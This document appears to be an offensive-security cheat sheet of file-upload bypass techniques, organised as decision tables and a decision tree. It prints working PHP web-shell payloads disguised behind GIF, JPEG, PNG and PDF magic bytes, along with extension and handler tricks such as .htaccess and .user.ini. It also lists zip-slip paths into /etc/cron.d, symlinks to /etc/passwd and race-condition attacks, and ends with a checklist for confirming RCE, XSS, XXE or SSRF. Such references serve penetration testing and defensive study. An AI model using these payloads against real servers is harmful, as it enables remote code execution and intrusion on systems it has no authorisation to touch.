# 📁 File Upload Bypass Decision Table

When file upload restrictions block your payload.

## Step 1: Identify the Check

| Behavior | Check type | Bypass difficulty |
|:---|:---|:---|
| Blocked before upload completes | Client-side JS | Easy — intercept with proxy |
| Error mentions file extension | Server-side extension check | Medium |
| Error mentions content type | MIME type check | Medium |
| Error mentions file content | Magic byte / content inspection | Hard |
| File uploads but doesn't render/execute | Server serves with safe Content-Type | Requires chaining |

## Step 2: Bypass by Check Type

### Client-Side Only
| Technique | How |
|:---|:---|
| Proxy intercept | Upload allowed file, change filename/content in Burp before it reaches server |
| Disable JavaScript | Remove client-side validation entirely |

### Extension Blacklist
| Technique | Example |
|:---|:---|
| Alternative extension | `.php` blocked → `.phtml`, `.php5`, `.phar`, `.phps` |
| Double extension | `shell.php.jpg` — Apache may execute based on first recognized extension |
| Null byte (legacy) | `shell.php%00.jpg` — terminates at null in older systems |
| Case variation | `.PHP`, `.Php`, `.pHp` |
| Trailing characters | `shell.php.`, `shell.php `, `shell.php::$DATA` (Windows) |
| Semicolon (IIS) | `shell.asp;.jpg` — IIS stops parsing at semicolon |

### Extension Whitelist
| Technique | Example |
|:---|:---|
| SVG upload | SVG files are "images" but support inline scripts and XML entities |
| HTML upload | `.html` or `.htm` may be whitelisted and renders in browser |
| Config file | `.htaccess` (Apache) or `web.config` (IIS) to change server behavior |
| Polyglot | File that is valid as both image and script simultaneously |

### MIME Type Check
| Technique | How |
|:---|:---|
| Content-Type header swap | Set `Content-Type: image/jpeg` while uploading script content |
| Multipart boundary | Manipulate boundary to confuse MIME detection |

### Magic Byte Check
| Technique | How |
|:---|:---|
| Prepend magic bytes | `GIF89a` header before your payload content |
| JPEG header | `\xFF\xD8\xFF\xE0` + payload |
| PNG header | `\x89PNG\r\n\x1a\n` + payload |
| PDF header | `%PDF-1.4` + payload in stream object |

### Content Inspection
| Technique | How |
|:---|:---|
| Image with EXIF payload | Embed script in EXIF metadata comment field |
| SVG with embedded script | SVG is XML — supports event handlers and script tags |
| DOCX/XLSX with XXE | Office files are ZIP archives containing XML — inject entities |
| PDF with JavaScript | PDF supports embedded JavaScript actions |



## Step 2b: Advanced Upload Bypass Techniques (20+)

### Extension-Based Bypasses
| # | Technique | Example | Server |
|:---|:---|:---|:---|
| 1 | Executable variants | `.php` -> `.php3`, `.php4`, `.php5`, `.php7`, `.pht`, `.phtml`, `.phar` | Apache |
| 2 | ASP/ASPX variants | `.asp` -> `.aspx`, `.ashx`, `.asmx`, `.aspq`, `.cer`, `.cdx` | IIS |
| 3 | JSP variants | `.jsp` -> `.jspx`, `.jsw`, `.jsv`, `.jspf` | Tomcat/Jetty |
| 4 | ColdFusion | `.cfm`, `.cfml`, `.cfc` | ColdFusion |
| 5 | Perl | `.pl`, `.pm`, `.cgi` | Apache mod_cgi |
| 6 | Ruby | `.rb`, `.rhtml`, `.erb` | Ruby/PHP |
| 7 | Python WSGI | `.py` (if uwsgi/Passenger configured) | Nginx/Apache |
| 8 | Serverless functions | `.js` (Node.js in serverless), `.go` (if CGI) | Cloud platforms |
| 9 | Double extension (Apache) | `file.php.jpg` or `file.jpg.php` | Apache AddHandler |
| 10 | Double extension (IIS) | `file.asp;.jpg` (IIS stops at `;`) | IIS 6 |
| 11 | Trailing chars | `file.asp.` (dot), `file.asp%20`, `file.asp::$DATA` | Windows file system |
| 12 | Null byte injection (legacy) | `file.php%00.jpg` (PHP < 5.3.4) | Old PHP |
| 13 | Unicode/UTF-8 overlong | `file.php%c0%ae.jpg` (overlong encoding) | Old IIS/PHP |
| 14 | MIME type charset confusion | `file.php;charset=utf-8` | Some parsers |
| 15 | Mixed case + extension | `file.PhP`, `file.pHp`, `file.PHP` | Case-sensitive filters |
| 16 | Reverse double extension | `file.jpg.php` -> executed as PHP | Apache MultiViews |
| 17 | Custom handler | Upload `.htaccess` to enable PHP in images dir | Apache-specific |
| 18 | `web.config` manipulation | Upload `web.config` to modify IIS handling | IIS-specific |
| 19 | `.user.ini` for PHP | Upload `.user.ini` with `auto_prepend_file=evil.jpg` | PHP-FPM |

### Content-Bypass Techniques
| # | Technique | How |
|:---|:---|:---|
| 1 | GIF magic bytes | `GIF89a<?php system($_GET['c']); ?>` prepended to PHP shell |
| 2 | JPEG magic bytes | `ÿØÿà<?php system($_GET['c']); ?>` |
| 3 | PNG magic bytes | `PNG

<?php system($_GET['c']); ?>` |
| 4 | PDF magic bytes | `%PDF-1.4 <?php system($_GET['c']); ?>` |
| 5 | Double magic bytes | `GIF89aÿØÿà<?php code ?>` (confuses detection) |
| 6 | EXIF injection | Use exiftool to inject PHP into EXIF Comment field of JPEG |
| 7 | iTXt chunk in PNG | Embed script in PNG iTXt metadata |
| 8 | Comment chunk in JPEG | Embed in JPEG COM segment |
| 9 | SVG polyglot | `<svg><script>alert(1)</script></svg>` as valid SVG image |
| 10 | Polyglot GIF+ZIP | `GIF89a[PK]` - valid GIF and valid ZIP simultaneously |
| 11 | ELF/script polyglot | File that runs as both ELF binary and shell script |
| 12 | XLSX with XXE | Office XML file with external entity injection |

### Compression/Archive-Based Bypasses
| # | Technique | How |
|:---|:---|:---|
| 1 | Zip slip path traversal | `../../../etc/cron.d/evil` in ZIP entry name |
| 2 | Symlink in tar | Symlink in tar file pointing to `/etc/passwd` |
| 3 | Symlink outside extraction | Symlink then follow to overwrite files outside target dir |
| 4 | ZIP bomb (DoS) | Massive compression ratio for resource exhaustion |
| 5 | ZIP with hard links | Hard link pointing outside extraction directory |
| 6 | RAR with absolute path | Absolute path in RAR entry (`C:\evil.php` or `/etc/evil.php`) |
| 7 | 7z with directory traversal | Traversal in 7z archive |
| 8 | Multiple archives in one file | First passes scan, second contains payload |

### Race Condition Bypass
| # | Technique | How |
|:---|:---|:---|
| 1 | Upload-validate-rollback race | Upload malicious file -> access it before validation deletes it |
| 2 | Time-of-check to time-of-use | File scanned as clean, then overwritten before rendering |
| 3 | Chunked upload race | Upload chunks that combine into malicious file post-validation |
| 4 | Parallel upload + move | Upload to tmp dir -> race between validation and move to final dir |

## Step 4: Upload Bypass Decision Tree

```
File upload blocked?
|-- Check WHAT is blocking:
|   |-- Client-side JS? -> Disable JS or intercept with proxy
|   |-- Extension check (blacklist)? -> Try alternative extensions
|   |-- Extension check (whitelist)? -> Try polyglot or config file upload
|   |-- MIME type check? -> Change Content-Type header
|   |-- Magic byte check? -> Prepend valid magic bytes
|   |-- Content inspection? -> Embed payload in EXIF/metadata
|
|-- If extension blacklist, try:
|   .php3, .php4, .php5, .pht, .phtml, .phar, .php7
|   .asp, .aspx, .ashx, .cer, .cdx, .asa
|   .jsp, .jspx, .jsw, .jsv
|   .shtml, .stm, .shtm (Server-Side Includes)
|   .pl, .py, .rb, .cgi
|
|-- If upload succeeds but doesn't execute:
|   |-- Check if file is on same origin
|   |-- Check Content-Disposition header when served
|   |-- Check if extension was changed by server
|   |-- Try path traversal in filename to reach webroot
|
|-- For SVG specifically:
|   |-- XSS: <script> and event handlers
|   |-- XXE: <!DOCTYPE> with external entities
|   |-- SSRF: <image href="http://internal">
|   |-- All three in one file!
```

## Step 3: Post-Upload Exploitation

| Scenario | Action |
|:---|:---|
| File uploaded but served as download | Check if you can access it via direct URL without Content-Disposition |
| File uploaded to CDN/S3 | Check if CDN serves with executable Content-Type |
| File renamed/randomized | Check if original filename is preserved in metadata or response |
| File uploaded to different domain | XSS on storage domain may chain with CORS on main app |

## Validation

- [ ] File uploads successfully
- [ ] File is accessible via direct URL
- [ ] File executes or renders as intended (not just stored)
- [ ] Confirmed impact (RCE, XSS, XXE, or SSRF achieved)
